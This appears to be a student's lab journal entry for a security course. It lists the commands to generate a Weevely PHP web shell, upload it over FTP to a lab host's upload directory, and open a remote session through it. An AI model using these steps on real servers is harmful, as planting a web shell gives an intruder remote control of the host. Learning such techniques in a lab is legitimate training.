## Generate PHP Agent With Weevely:
* `weevely generate PASSWORD ~/chief.php`

## Upload the Agent to Pippin:
* Log into pippin using ftp: `ftp -i 10.0.5.25`
* Change to the `upload` directory
* Upload the file: `put chief.php`

## Establish Weevely Session:
* `weevely http://10.0.5.25/upload/chief.php PASSWORD`

***

## Reflection
* Link to my reflection for this lab:
 * [Weevely Lab Reflection](https://github.com/jacktbroph/Tech-Journal/wiki/Lab-8.1:-Weevely-Reflection)